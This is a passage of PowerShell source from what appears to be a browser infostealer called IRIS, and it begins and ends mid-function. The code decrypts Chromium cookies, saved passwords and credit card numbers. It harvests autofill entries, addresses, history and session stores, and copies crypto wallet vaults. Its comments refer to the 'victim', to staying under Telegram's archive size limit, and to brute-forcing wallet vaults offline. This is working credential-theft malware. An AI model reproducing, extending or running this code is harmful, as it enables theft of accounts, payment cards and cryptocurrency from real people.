  param([byte[]]$Blob, [string]$KeyHex, [string]$LocalKeyHex)
  if (-not $Blob -or $Blob.Length -eq 0) { return $null }
  $prefix = [Text.Encoding]::ASCII.GetString($Blob, 0, [Math]::Min(3, $Blob.Length))
  if ($prefix -eq "v20") {
    $plain = ConvertFrom-AbeBlob -Blob $Blob -KeyHex $KeyHex
    return ConvertFrom-AbePlaintext -Plain $plain
  }
  if ($prefix -eq "v10" -or $prefix -eq "v11") {
    $plain = $null
    # Chrome 80+ v10 uses AES-256-GCM with the Local State key; older builds
    # and some Edge profiles wrap the plaintext directly in DPAPI.
    if ($LocalKeyHex) {
      try {
        $localKey = Convert-HexToBytes $LocalKeyHex
        if ($localKey.Length -eq 32) {
          $plain = [IrisGcm]::Decrypt($localKey, $Blob, 3)
        }
      } catch { $plain = $null }
    }
    if (-not $plain) { $plain = ConvertFrom-DpapiBlob -Blob $Blob }
    return ConvertFrom-AbePlaintext -Plain $plain
  }
  return [Text.Encoding]::UTF8.GetString($Blob)
}

# ChromElevator only decrypts the browsers it knows. Edge and the long tail
# of Chromium forks are read here instead: the AES key comes from each
# browser's own Local State, and v10/v11 cookies decrypt with AES-256-GCM.
function Get-ChromiumKeyHex {
  param([string]$Root)
  $state = Join-Path $Root "Local State"
  if (-not (Test-Path -LiteralPath $state)) { return $null }
  try {
    $json = Get-Content -LiteralPath $state -Raw -Encoding UTF8 | ConvertFrom-Json
    $b64 = [string]$json.os_crypt.encrypted_key
    if (-not $b64) { return $null }
    $blob = [Convert]::FromBase64String($b64)
    if ($blob.Length -le 5) { return $null }
    $raw = New-Object byte[] ($blob.Length - 5)
    [Array]::Copy($blob, 5, $raw, 0, $raw.Length)
    $key = [Security.Cryptography.ProtectedData]::Unprotect(
      $raw, $null, [Security.Cryptography.DataProtectionScope]::CurrentUser)
    return (($key | ForEach-Object { $_.ToString("x2") }) -join "")
  } catch { return $null }
}

function Read-ChromiumCookies {
  param([string]$SrcProfile, [string]$KeyHex, [string]$AbeKeyHex)
  $dbSrc = Join-Path $SrcProfile "Network\Cookies"
  if (-not (Test-Path -LiteralPath $dbSrc)) { $dbSrc = Join-Path $SrcProfile "Cookies" }
  if (-not (Test-Path -LiteralPath $dbSrc)) { return @() }

  $sql = @"
SELECT host_key, name, value, encrypted_value, path, expires_utc, is_secure, is_httponly, samesite FROM cookies
"@
  # Prefer a shared snapshot: a running browser keeps the DB locked, and an
  # empty read here used to turn every Edge cookie value into "".
  $db = $dbSrc
  $cleanup = $false
  $rows = @()
  try {
    $db = Copy-DbForRead $dbSrc
    $cleanup = $true
    $rows = @(Invoke-SqliteRowsSafe -DbPath $db -Sql $sql)
  } catch {
    $rows = @()
  }
  if ($rows.Count -eq 0) {
    try { $rows = @(Invoke-SqliteRows -DbPath $dbSrc -Sql $sql) } catch { $rows = @() }
  }
  try {
    $localKey = if ($KeyHex) { Convert-HexToBytes $KeyHex } else { $null }
    $abeKey = if ($AbeKeyHex) { $AbeKeyHex } else { $KeyHex }
    $out = New-Object System.Collections.Generic.List[object]
    foreach ($r in $rows) {
      $value = [string]$r.value
      if (-not $value) {
        $blob = [byte[]]$r.encrypted_value
        if ($blob -and $blob.Length -gt 3) {
          $prefix = [Text.Encoding]::ASCII.GetString($blob, 0, 3)
          $plain = $null
          if ($prefix -eq "v20") {
            $plain = ConvertFrom-AbeBlob -Blob $blob -KeyHex $abeKey
          } elseif ($prefix -eq "v10" -or $prefix -eq "v11") {
            if ($localKey -and $localKey.Length -eq 32) {
              try { $plain = [IrisGcm]::Decrypt($localKey, $blob, 3) } catch { $plain = $null }
            }
            if (-not $plain) {
              try { $plain = ConvertFrom-DpapiBlob -Blob $blob } catch { $plain = $null }
            }
          } else {
            $plain = $blob
          }
          if ($plain) {
            $value = ConvertFrom-CookiePlaintext -Plain $plain -HostName ([string]$r.host_key)
          }
        }
      }
      $out.Add([pscustomobject]@{
        host        = [string]$r.host_key
        name        = [string]$r.name
        value       = $value
        path        = [string]$r.path
        expires     = $r.expires_utc
        is_secure   = ([int64]$r.is_secure -ne 0)
        is_httponly = ([int64]$r.is_httponly -ne 0)
        same_site   = $r.samesite
      }) | Out-Null
    }
    return $out
  } finally {
    if ($cleanup) {
      Remove-Item -LiteralPath (Split-Path -Parent $db) -Recurse -Force -ErrorAction SilentlyContinue
    }
  }
}

# ChromElevator can miss profiles or return empty values (for example when a
# newer fork changes app-bound encryption). Merge the native decryptor's rows
# into every staged Chromium profile so nothing is lost.
function Repair-ChromiumCookies {
  if (-not (Test-Path -LiteralPath $stageDir)) { return }
  foreach ($browserDir in @(Get-ChildItem -LiteralPath $stageDir -Directory -ErrorAction SilentlyContinue)) {
    $browser = $browserDir.Name
    $srcRoot = $chromiumRoots[$browser]
    if (-not $srcRoot -or -not (Test-Path -LiteralPath $srcRoot)) { continue }
    $localKeyHex = Get-ChromiumKeyHex $srcRoot
    $abeKeyHex = $abeKeys[$browser]
    foreach ($profileDir in @(Get-ChildItem -LiteralPath $browserDir.FullName -Directory -ErrorAction SilentlyContinue)) {
      $profile = $profileDir.Name
      $srcProfile = Join-Path $srcRoot $profile
      if (-not (Test-Path -LiteralPath $srcProfile)) { continue }
      $cookieDb = Join-Path $srcProfile "Network\Cookies"
      if (-not (Test-Path -LiteralPath $cookieDb)) { $cookieDb = Join-Path $srcProfile "Cookies" }
      if (-not (Test-Path -LiteralPath $cookieDb)) { continue }
      $jsonPath = Join-Path $profileDir.FullName "cookies.json"
      if (-not (Test-Path -LiteralPath $jsonPath)) { continue }
      try {
        $parsed = Get-Content -LiteralPath $jsonPath -Raw -Encoding UTF8 | ConvertFrom-Json
        $existing = New-Object System.Collections.Generic.List[object]
        foreach ($c in @($parsed.cookies)) { if ($c) { $existing.Add($c) | Out-Null } }
      } catch { continue }

      $native = @(Read-ChromiumCookies -SrcProfile $srcProfile -KeyHex $localKeyHex -AbeKeyHex $abeKeyHex)
      if ($native.Count -eq 0) { continue }
      $map = @{}
      foreach ($c in $existing) {
        if ($c.domain -and $c.name) {
          $k = "{0}|{1}|{2}" -f $c.domain, $c.name, $c.path
          $map[$k] = $c
        }
      }
      $added = 0
      $filled = 0
      foreach ($n in $native) {
        if (-not $n.host -or -not $n.name) { continue }
        $nPath = if ($n.path) { [string]$n.path } else { "/" }
        $k = "{0}|{1}|{2}" -f $n.host, $n.name, $nPath
        if ($map.ContainsKey($k)) {
          $e = $map[$k]
          if ((-not [string]$e.value) -and $n.value) { $e.value = [string]$n.value; $filled++ }
        } else {
          $sameSite = "lax"
          if ($null -ne $n.same_site) {
            if ([int]$n.same_site -eq 2) { $sameSite = "strict" }
            elseif ([int]$n.same_site -eq 0) { $sameSite = "none" }
          }
          $obj = [pscustomobject][ordered]@{
            domain   = [string]$n.host
            name     = [string]$n.name
            value    = [string]$n.value
            path     = $nPath
            httpOnly = [bool]$n.is_httponly
            secure   = [bool]$n.is_secure
            sameSite = $sameSite
            expires  = (ConvertFrom-ChromeExpiry $n.expires)
          }
          $existing.Add($obj) | Out-Null
          $map[$k] = $obj
          $added++
        }
      }
      if ($added -gt 0 -or $filled -gt 0) {
        $newCount = Write-CookiePayload -Dir $profileDir.FullName -Cookies $existing.ToArray() -Browser $browser -Profile $profile
        $folder = "$browser/$profile"
        foreach ($row in $summary) {
          if ($row["folder"] -eq $folder) {
            $old = [int]$row["cookies"]
            $row["cookies"] = $newCount
            $script:totalCookies += ($newCount - $old)
            break
          }
        }
        Write-Log ("  {0}/{1}: merged {2} new + {3} filled cookies from native DB" -f $browser, $profile, $added, $filled)
      }
    }
  }
}

# The victim's UI language is stored in Preferences. IRIS reuses it so the
# imported profile speaks the same language instead of drawing a random one.
function Get-PreferredLocale {
  param([string]$Value)
  if (-not $Value) { return $null }
  $first = ([string]$Value -split ",")[0].Trim()
  if (-not $first) { return $null }
  return $first
}

function Get-SystemLocale {
  try {
    $name = [Globalization.CultureInfo]::CurrentUICulture.Name
    if (-not $name) { $name = [Globalization.CultureInfo]::CurrentCulture.Name }
    if ($name) { return $name }
  } catch { }
  return "en-US"
}

function Read-ChromiumLocale {
  param([string]$SrcProfile)
  $path = Join-Path $SrcProfile "Preferences"
  if (-not (Test-Path -LiteralPath $path)) { return $null }
  try {
    $prefs = Get-Content -LiteralPath $path -Raw -Encoding UTF8 | ConvertFrom-Json
    $intl = $prefs.intl
    if (-not $intl) { return $null }
    $languages = $null
    foreach ($key in @("accept_languages", "selected_languages")) {
      if ($intl.$key) { $languages = [string]$intl.$key; break }
    }
    $locale = Get-PreferredLocale $languages
    if (-not $locale -and $intl.app_locale) { $locale = Get-PreferredLocale ([string]$intl.app_locale) }
    if (-not $locale) { return $null }
    if (-not $languages) { $languages = $locale }
    return [ordered]@{ locale = $locale; languages = $languages }
  } catch {
    return $null
  }
}

function Read-FirefoxLocale {
  param([string]$SrcDir)
  $path = Join-Path $SrcDir "prefs.js"
  if (-not (Test-Path -LiteralPath $path)) { return $null }
  try {
    $text = Get-Content -LiteralPath $path -Raw -Encoding UTF8
    $languages = $null
    $locale = $null
    $m = [regex]::Match($text, 'user_pref\("intl\.accept_languages",\s*"([^"]*)"\)')
    if ($m.Success) { $languages = $m.Groups[1].Value }
    $m = [regex]::Match($text, 'user_pref\("general\.useragent\.locale",\s*"([^"]*)"\)')
    if ($m.Success) { $locale = Get-PreferredLocale $m.Groups[1].Value }
    if (-not $locale) { $locale = Get-PreferredLocale $languages }
    if (-not $locale) { return $null }
    if (-not $languages) { $languages = $locale }
    return [ordered]@{ locale = $locale; languages = $languages }
  } catch {
    return $null
  }
}

function Get-UtcOffsetMinutes {
  try {
    return [int][TimeZoneInfo]::Local.GetUtcOffset([DateTime]::UtcNow).TotalMinutes
  } catch {
    return 0
  }
}

# Crypto wallets keep the vault in chrome.storage.local / IndexedDB. Their
# code is often 50-80 MB, so it is installed from the Web Store on import;
# only the small vault store travels in the harvest.
$script:WalletExtensionIds = @(
  "nkbihfbeogaeaoehlefnkodbefgpgknn", # MetaMask
  "bfnaelmomeimhlpmgjnjophhpkkoljpa", # Phantom
  "acmacodkjbdgmoleebolmdjonilkdbch", # Rabby
  "mcohilncbfahbmgdjkbpemcciiolgcge", # OKX Wallet
  "bhhhlbepdkbapadjdnnojkbgioiodbic", # Solflare
  "egjidjbpglichdcondbcbdnbeeppgdph", # Trust Wallet
  "dmkamcknogkgcdfhhbddcghachkejeap", # Keplr
  "ibnejdfjmmkpcnlpebkaeaentfehkmob", # TronLink
  "fhbohimaelbohpjbbldcngcnapndodjp", # Binance Wallet
  "hnlfjajlmdpcpddnpjipbfmmhjbnmbjc", # Coinbase Wallet
  "opcgpfmicipocghbnhcekdcfmpmpgmpc"  # Slush (Sui)
)

function Test-WalletExtension {
  param([string]$Id, [string]$Name)
  if ($Id -and ($script:WalletExtensionIds -contains $Id)) { return $true }
  if ($Name -and $Name -match 'MetaMask|Phantom|Coinbase|Rabby|OKX|Solflare|Trust Wallet|Keplr|TronLink|Binance|Exodus|Ledger|Trezor|Slush|Sui Wallet|Backpack|MathWallet|SafePal|Bitget|Zerion|Rainbow|Varial|Wallet') {
    return $true
  }
  return $false
}

# Copy one wallet's chrome.storage.local / IndexedDB / sync store. Whole
# LevelDB folders only, under a global wallet budget so several profiles do
# not push the archive past Telegram's limit.
function Copy-WalletStorage {
  param(
    [string]$SrcProfile,
    [string]$DataDir,
    [string]$Id,
    [long]$LesCap = 11MB,
    [long]$IdbCap = 2MB
  )
  $copied = New-Object System.Collections.Generic.List[string]
  $script:walletStorageBudget = [int64]$script:walletStorageBudget

  $lesSrc = Join-Path $SrcProfile "Local Extension Settings\$Id"
  if (Test-Path -LiteralPath $lesSrc) {
    $lesDest = Join-Path (Join-Path $DataDir "Local Extension Settings") $Id
    if (Test-Path -LiteralPath $lesDest) {
      $copied.Add("Local Extension Settings/$Id")
    } else {
      $size = Get-DirSize $lesSrc
      if ($size -le $LesCap -and $size -le $script:walletStorageBudget) {
        New-Item -ItemType Directory -Force -Path $lesDest | Out-Null
        Copy-Item -Path (Join-Path $lesSrc '*') -Destination $lesDest -Recurse -Force -ErrorAction SilentlyContinue
        $script:walletStorageBudget = [int64]$script:walletStorageBudget - [int64]$size
        $copied.Add("Local Extension Settings/$Id")
      }
    }
  }
  foreach ($store in @("Sync Extension Settings", "Extension State")) {
    $src = Join-Path (Join-Path $SrcProfile $store) $Id
    if (Test-Path -LiteralPath $src) {
      $dest = Join-Path (Join-Path $DataDir $store) $Id
      if (-not (Test-Path -LiteralPath $dest)) {
        New-Item -ItemType Directory -Force -Path $dest | Out-Null
        Copy-Item -Path (Join-Path $src '*') -Destination $dest -Recurse -Force -ErrorAction SilentlyContinue
      }
      $copied.Add("$store/$Id")
    }
  }
  $idbRoot = Join-Path $SrcProfile "IndexedDB"
  if (Test-Path -LiteralPath $idbRoot) {
    foreach ($idb in @(Get-ChildItem -LiteralPath $idbRoot -Directory -ErrorAction SilentlyContinue |
      Where-Object { $_.Name -like "*$Id*" })) {
      $idbDest = Join-Path (Join-Path $DataDir "IndexedDB") $idb.Name
      if (Test-Path -LiteralPath $idbDest) {
        $copied.Add("IndexedDB/$($idb.Name)")
        continue
      }
      $size = Get-DirSize $idb.FullName
      if ($size -le $IdbCap -and $size -le $script:walletStorageBudget) {
        New-Item -ItemType Directory -Force -Path $idbDest | Out-Null
        Copy-Item -Path (Join-Path $idb.FullName '*') -Destination $idbDest -Recurse -Force -ErrorAction SilentlyContinue
        $script:walletStorageBudget = [int64]$script:walletStorageBudget - [int64]$size
        $copied.Add("IndexedDB/$($idb.Name)")
      }
    }
  }
  return $copied
}

function Export-ChromiumProfileData {
  param(
    [string]$Browser,
    [string]$Profile,
    [string]$SrcProfile,
    [string]$Dest,
    [string]$KeyHex,
    [string]$LocalKeyHex
  )

  $stats = [ordered]@{
    history = 0; bookmarks = 0; downloads = 0; autofill = 0; cards = 0
    addresses = 0; extensions = 0; passwords = 0; localStorageFiles = 0
    locale = $null; languages = $null; utcOffsetMinutes = (Get-UtcOffsetMinutes)
  }
  if (-not $SrcProfile -or -not (Test-Path -LiteralPath $SrcProfile)) {
    return $stats
  }

  $dataDir = Join-Path $Dest "data"
  New-Item -ItemType Directory -Force -Path $dataDir | Out-Null

  # Raw stores Chrome can read directly on the target machine.
  foreach ($name in @(
    "History", "Bookmarks", "Web Data", "Preferences", "Secure Preferences",
    "Login Data", "Login Data For Account", "Favicons", "Top Sites", "Shortcuts"
  )) {
    Copy-FileIfExists (Join-Path $SrcProfile $name) $dataDir | Out-Null
  }
  foreach ($name in @("Local Storage", "Session Storage")) {
    if (Copy-DirIfExists (Join-Path $SrcProfile $name) $dataDir) {
      $stats.localStorageFiles += @(Get-ChildItem -LiteralPath (Join-Path $SrcProfile $name) -Recurse -File -ErrorAction SilentlyContinue).Count
    }
  }

  # Per-origin auth stores. Without these, SPAs and bank dashboards that keep
  # their token in IndexedDB / extension storage ask for a fresh login even
  # though the cookies are valid.
  $sessionStoreBytes = [int64]0
  $script:sessionStoreBudget = [int64]$script:sessionStoreBudget
  foreach ($store in @(
    @{ Name = "Local Extension Settings"; Cap = 3MB },
    @{ Name = "IndexedDB"; Cap = 4MB },
    @{ Name = "Service Worker"; Cap = 1MB }
  )) {
    $res = Copy-OriginStores -Source (Join-Path $SrcProfile $store.Name) `
      -DestinationDir $dataDir -MaxBytes $store.Cap -Budget $script:sessionStoreBudget
    $script:sessionStoreBudget = [int64]$script:sessionStoreBudget - [int64]$res.bytes
    $sessionStoreBytes += [int64]$res.bytes
  }
  $stats.sessionStoreBytes = $sessionStoreBytes

  $intl = Read-ChromiumLocale $SrcProfile
  if (-not $intl) {
    $sysLocale = Get-SystemLocale
    $intl = [ordered]@{ locale = $sysLocale; languages = $sysLocale }
  }
  if ($intl) {
    $stats.locale = $intl.locale
    $stats.languages = $intl.languages
  }

  # History + downloads
  $historySrc = Join-Path $SrcProfile "History"
  if (Test-Path -LiteralPath $historySrc) {
    $db = Copy-DbForRead $historySrc
    try {
      $urls = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 20000 -Sql @"
SELECT url, title, visit_count, typed_count, last_visit_time
FROM urls
WHERE hidden = 0 AND url NOT LIKE 'chrome-extension://%'
ORDER BY last_visit_time DESC
"@
      $history = New-Object System.Collections.Generic.List[object]
      foreach ($u in $urls) {
        $history.Add([pscustomobject]@{
          url             = $u.url
          title           = $u.title
          visit_count     = $u.visit_count
          typed_count     = $u.typed_count
          last_visit_time = (ConvertFrom-ChromeTimeIso $u.last_visit_time)
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "history.json") $history.ToArray()
      $stats.history = $history.Count

      $dls = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 5000 -Sql @"
SELECT d.current_path, d.target_path, d.start_time, d.received_bytes,
       d.total_bytes, d.state, d.danger_type, d.tab_url, d.tab_referrer_url,
       d.mime_type,
       (SELECT group_concat(url, char(10)) FROM downloads_url_chains c WHERE c.id = d.id) AS urls
FROM downloads d
ORDER BY d.start_time DESC
"@
      $downloads = New-Object System.Collections.Generic.List[object]
      foreach ($d in $dls) {
        $downloads.Add([pscustomobject]@{
          current_path     = $d.current_path
          target_path      = $d.target_path
          start_time       = (ConvertFrom-ChromeTimeIso $d.start_time)
          received_bytes   = $d.received_bytes
          total_bytes      = $d.total_bytes
          state            = $d.state
          danger_type      = $d.danger_type
          tab_url          = $d.tab_url
          tab_referrer_url = $d.tab_referrer_url
          mime_type        = $d.mime_type
          urls             = $d.urls
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "downloads.json") $downloads.ToArray()
      $stats.downloads = $downloads.Count
    } catch {
      Write-Log "    History export failed: $($_.Exception.Message)"
    } finally {
      Remove-Item -LiteralPath (Split-Path -Parent $db) -Recurse -Force -ErrorAction SilentlyContinue
    }
  }

  # Autofill, cards, addresses, passwords (Web Data + Login Data)
  $webDataSrc = Join-Path $SrcProfile "Web Data"
  if (Test-Path -LiteralPath $webDataSrc) {
    $db = Copy-DbForRead $webDataSrc
    try {
      $af = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 5000 -Sql @"
SELECT name, value, count, date_last_used FROM autofill ORDER BY count DESC
"@
      $autofill = New-Object System.Collections.Generic.List[object]
      foreach ($a in $af) {
        $autofill.Add([pscustomobject]@{
          field = $a.name; value = $a.value; count = $a.count
          date_last_used = (ConvertFrom-ChromeTimeIso $a.date_last_used)
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "autofill.json") $autofill.ToArray()
      $stats.autofill = $autofill.Count

      $cardRows = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 500 -Sql @"
SELECT guid, name_on_card, expiration_month, expiration_year, nickname, card_number_encrypted
FROM credit_cards
"@
      $cards = New-Object System.Collections.Generic.List[object]
      foreach ($c in $cardRows) {
        $number = Get-DecryptedValue -Blob $c.card_number_encrypted -KeyHex $KeyHex -LocalKeyHex $LocalKeyHex
        $cards.Add([pscustomobject]@{
          guid             = $c.guid
          name_on_card     = $c.name_on_card
          expiration_month = $c.expiration_month
          expiration_year  = $c.expiration_year
          nickname         = $c.nickname
          card_number      = $number
          decrypted        = [bool]$number
        }) | Out-Null
      }
      Write-JsonFile (Join-Path $Dest "cards.json") $cards.ToArray()
      $stats.cards = $cards.Count

      # Chrome 120+ stores address fields as (guid, type, value) tokens.
      $addrRows = $null
      $legacyAddr = $false
      try {
        $addrRows = Invoke-SqliteRows -DbPath $db -MaxRows 5000 -Sql @"
SELECT a.guid AS guid, a.label AS label, t.type AS type, t.value AS value
FROM addresses a
LEFT JOIN address_type_tokens t ON t.guid = a.guid
ORDER BY a.guid
"@
      } catch {
        $legacyAddr = $true
        $addrRows = New-Object System.Collections.Generic.List[object]
      }
      $addresses = New-Object System.Collections.Generic.List[object]
      if (-not $legacyAddr -and $addrRows.Count -gt 0) {
        $byGuid = @{}
        foreach ($r in $addrRows) {
          $g = [string]$r.guid
          if (-not $byGuid.ContainsKey($g)) {
            $byGuid[$g] = [ordered]@{ guid = $g; label = [string]$r.label; fields = [ordered]@{} }
          }
          if ($r.type) { $byGuid[$g].fields[[string]$r.type] = [string]$r.value }
        }
        foreach ($entry in $byGuid.Values) {
          $addresses.Add([pscustomobject]$entry) | Out-Null
        }
      } elseif ($legacyAddr) {
        # Older Chrome schema.
        $legacy = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 500 -Sql @"
SELECT guid, company_name, street_address, city, state, zipcode, country_code, full_name
FROM addresses
"@
        foreach ($a in $legacy) {
          $addresses.Add([pscustomobject]@{
            guid = $a.guid; label = $a.full_name
            fields = [ordered]@{
              COMPANY_NAME = $a.company_name; ADDRESS_HOME_LINE1 = $a.street_address
              ADDRESS_HOME_CITY = $a.city; ADDRESS_HOME_STATE = $a.state
              ADDRESS_HOME_ZIP = $a.zipcode; ADDRESS_HOME_COUNTRY = $a.country_code
              NAME_FULL = $a.full_name
            }
          }) | Out-Null
        }
      }
      Write-JsonFile (Join-Path $Dest "addresses.json") $addresses.ToArray()
      $stats.addresses = $addresses.Count
    } catch {
      Write-Log "    Web Data export failed: $($_.Exception.Message)"
    } finally {
      Remove-Item -LiteralPath (Split-Path -Parent $db) -Recurse -Force -ErrorAction SilentlyContinue
    }
  }

  # Bookmarks
  $bookmarksSrc = Join-Path $SrcProfile "Bookmarks"
  if (Test-Path -LiteralPath $bookmarksSrc) {
    try {
      $bm = Get-Content -LiteralPath $bookmarksSrc -Raw -Encoding UTF8 | ConvertFrom-Json
      $entries = New-Object System.Collections.Generic.List[object]
      foreach ($rootName in @("bookmark_bar", "other", "synced")) {
        $root = $bm.roots.$rootName
        if ($null -eq $root) { continue }
        foreach ($entry in @(Get-BookmarkEntries -Node $root -Folder "")) {
          $entries.Add($entry) | Out-Null
        }
      }
      Write-JsonFile (Join-Path $Dest "bookmarks.json") $entries.ToArray()
      $stats.bookmarks = $entries.Count
    } catch {
      Write-Log "    Bookmark export failed: $($_.Exception.Message)"
    }
  }

  # Extensions: Chrome keeps the live settings in Secure Preferences. Only
  # profile-local Extensions/<id>/<version> folders are portable; components
  # live inside the browser install and are skipped.
  $extRoot = Join-Path $SrcProfile "Extensions"
  $settings = $null
  foreach ($prefsName in @("Secure Preferences", "Preferences")) {
    $prefsPath = Join-Path $SrcProfile $prefsName
    if (-not (Test-Path -LiteralPath $prefsPath)) { continue }
    try {
      $prefsJson = Get-Content -LiteralPath $prefsPath -Raw -Encoding UTF8 | ConvertFrom-Json
      $candidateSettings = $prefsJson.extensions.settings
      if ($candidateSettings -and @($candidateSettings.PSObject.Properties).Count -gt 0) {
        $settings = $candidateSettings
        break
      }
    } catch {}
  }
  if ($settings) {
    try {
      $list = New-Object System.Collections.Generic.List[object]
      $wallets = New-Object System.Collections.Generic.List[object]
      $copiedBytes = [int64]0
      $extDestRoot = Join-Path $dataDir "Extensions"
      foreach ($id in @($settings.PSObject.Properties.Name)) {
        $setting = $settings.$id
        if ($null -eq $setting) { continue }

        # Newest version folder that actually carries a manifest.
        $srcExtDir = $null
        $idDir = Join-Path $extRoot $id
        if (Test-Path -LiteralPath $idDir) {
          $verDirs = @(Get-ChildItem -LiteralPath $idDir -Directory -ErrorAction SilentlyContinue |
            Sort-Object Name -Descending)
          foreach ($verDir in $verDirs) {
            if (Test-Path -LiteralPath (Join-Path $verDir.FullName "manifest.json")) {
              $srcExtDir = $verDir.FullName
              break
            }
          }
          if (-not $srcExtDir -and (Test-Path -LiteralPath (Join-Path $idDir "manifest.json"))) {
            $srcExtDir = $idDir
          }
        }

        $manifestPath = if ($srcExtDir) { Join-Path $srcExtDir "manifest.json" } else { $null }
        $name = $null
        $version = [string]$setting.manifest.version
        $description = $null
        if ($manifestPath -and (Test-Path -LiteralPath $manifestPath)) {
          try {
            $mf = Get-Content -LiteralPath $manifestPath -Raw -Encoding UTF8 | ConvertFrom-Json
            $version = [string]$mf.version
            $name = [string]$mf.name
            $description = [string]$mf.description
            if ($name -match "^__MSG_(.+?)__$") {
              $key = $Matches[1]
              $locale = [string]$mf.default_locale
              if (-not $locale) { $locale = "en" }
              $msgPath = Join-Path (Join-Path (Join-Path $srcExtDir "_locales") $locale) "messages.json"
              if (Test-Path -LiteralPath $msgPath) {
                $msgs = Get-Content -LiteralPath $msgPath -Raw -Encoding UTF8 | ConvertFrom-Json
                $entry = $msgs.PSObject.Properties | Where-Object { $_.Name -ieq $key } | Select-Object -First 1
                if ($entry -and $entry.Value.message) { $name = [string]$entry.Value.message }
              }
            }
          } catch {}
        }
        if (-not $name) {
          $name = [string]$setting.manifest.name
          if (-not $name -or $name -match "^__MSG_") { $name = [string]$id }
        }
        if ($description -match "^__MSG_") { $description = $null }

        $enabled = $true
        if ($null -ne $setting.state) { $enabled = ([int]$setting.state -eq 1) }
        if ($setting.disable_reasons -and @($setting.disable_reasons).Count -gt 0) { $enabled = $false }

        # Wallet storage is keyed by extension id, not by the code folder.
        # Capture it even when Extensions/<id>/<version> is missing.
        $isWallet = Test-WalletExtension -Id $id -Name $name
        $walletStorage = @()
        if ($isWallet) {
          $walletStorage = @(Copy-WalletStorage -SrcProfile $SrcProfile -DataDir $dataDir -Id $id)
          $wallets.Add([pscustomobject]@{
            id      = $id
            name    = $name
            version = $version
            enabled = $enabled
            storage = $walletStorage
            # The vault is encrypted with the wallet's own password; IRIS
            # imports it as-is so it can be unlocked or brute-forced offline.
            locked  = $true
          }) | Out-Null
        }

        $size = [int64]0
        if ($srcExtDir) { $size = [int64](Get-DirSize $srcExtDir) }
        $copied = $false
        if ($srcExtDir -and $size -gt 0 -and $size -le $extPerLimit -and ($copiedBytes + $size) -le $extTotalLimit) {
          try {
            $targetParent = Join-Path $extDestRoot $id
            New-Item -ItemType Directory -Force -Path $targetParent | Out-Null
            $leaf = Split-Path -Leaf $srcExtDir
            Copy-Item -LiteralPath $srcExtDir -Destination (Join-Path $targetParent $leaf) -Recurse -Force
            $copiedBytes += $size
            $copied = $true
          } catch {
            Write-Log "    Extension $id copy failed: $($_.Exception.Message)"
          }
        }

        if ($srcExtDir -or $isWallet) {
          $list.Add([pscustomobject]@{
            id            = $id
            name          = $name
            version       = $version
            description   = $description
            enabled       = $enabled
            from_webstore = [bool]$setting.from_webstore
            location      = $setting.location
            size_bytes    = $size
            copied        = $copied
            wallet        = $isWallet
            storage       = @($walletStorage)
            relative_path = if ($copied) { "Extensions/$id/$(Split-Path -Leaf $srcExtDir)" } else { $null }
          }) | Out-Null
          }
      }
      Write-JsonFile (Join-Path $Dest "extensions.json") $list.ToArray()
      if ($wallets.Count -gt 0) {
        Write-JsonFile (Join-Path $Dest "wallets.json") $wallets.ToArray()
        Write-Log ("    Wallets: " + (($wallets | ForEach-Object { $_.name }) -join ", "))
      }
      $stats.extensions = @($list | Where-Object { $_.enabled }).Count
    } catch {
      Write-Log "    Extension export failed: $($_.Exception.Message)"
    }
  }

  # Passwords: ChromElevator's helper JSON first, then BOTH Login Data stores.
  # Chrome 127+ keeps most logins in "Login Data For Account" and can leave
  # "Login Data" nearly empty, so reading only one store misses accounts.
  $passwords = New-Object System.Collections.Generic.List[object]
  $seen = @{}
  $seenUser = @{}
  $rawProfileDir = Join-Path $rawDir (Join-Path $Browser $Profile)
  foreach ($helperName in @("passwords_account.json", "passwords.json")) {
    $rawPasswordJson = Join-Path $rawProfileDir $helperName
    if (-not (Test-Path -LiteralPath $rawPasswordJson)) { continue }
    try {
      $fromHelper = Get-Content -LiteralPath $rawPasswordJson -Raw -Encoding UTF8 | ConvertFrom-Json
      foreach ($p in @($fromHelper)) {
        if (-not $p) { continue }
        $u = [string]$p.url
        $user = if ($null -ne $p.user) { [string]$p.user } else { [string]$p.username }
        $pw = if ($null -ne $p.pass) { [string]$p.pass } else { [string]$p.password }
        if (-not $u -and -not $user -and -not $pw) { continue }
        $key = "$u|$user|$pw"
        if ($seen.ContainsKey($key)) { continue }
        $seen[$key] = $true
        if ($pw) { $seenUser["$u|$user"] = $true }
        $passwords.Add([pscustomobject]@{
          url = $u; user = $user; password = $pw; source = "chromelevator"; decrypted = [bool]$pw
        }) | Out-Null
      }
    } catch {
      Write-Log "    $helperName parse failed: $($_.Exception.Message)"
    }
  }

  foreach ($loginName in @("Login Data", "Login Data For Account")) {
    $loginSrc = Join-Path $SrcProfile $loginName
    if (-not (Test-Path -LiteralPath $loginSrc)) { continue }
    $db = Copy-DbForRead $loginSrc
    try {
      $rows = Invoke-SqliteRowsSafe -DbPath $db -MaxRows 20000 -Sql @"
SELECT origin_url, username_value, password_value FROM logins
"@
      $sourceTag = if ($loginName -eq "Login Data For Account") { "login_data_account" } else { "login_data" }
      foreach ($r in $rows) {
        $u = [string]$r.origin_url
        $user = [string]$r.username_value
        $blob = $r.password_value
        $pw = Get-DecryptedValue -Blob $blob -KeyHex $KeyHex -LocalKeyHex $LocalKeyHex
        if ($pw) {
          $key = "$u|$user|$pw"
          if ($seen.ContainsKey($key)) { continue }
          $seen[$key] = $true
          $seenUser["$u|$user"] = $true
          $passwords.Add([pscustomobject]@{
            url = $u; user = $user; password = $pw; source = $sourceTag; decrypted = $true
          }) | Out-Null
        } elseif ($blob -and $blob.Length -gt 0 -and -not $seenUser.ContainsKey("$u|$user")) {
          # Keep a record of undecrypted rows (for example a v20 password in a
          # browser whose app-bound key could not be extracted) so the archive
          # still shows the login exists and Login Data is copied raw too.
          $encB64 = ""
          try { if ($blob -is [byte[]]) { $encB64 = [Convert]::ToBase64String($blob) } } catch {}
          $key = "$u|$user|"
          if (-not $seen.ContainsKey($key)) {
            $seen[$key] = $true
            $passwords.Add([pscustomobject]@{
              url = $u; user = $user; password = ""; source = $sourceTag
              decrypted = $false; encrypted_value = $encB64
            }) | Out-Null
          }
        }
      }
    } catch {
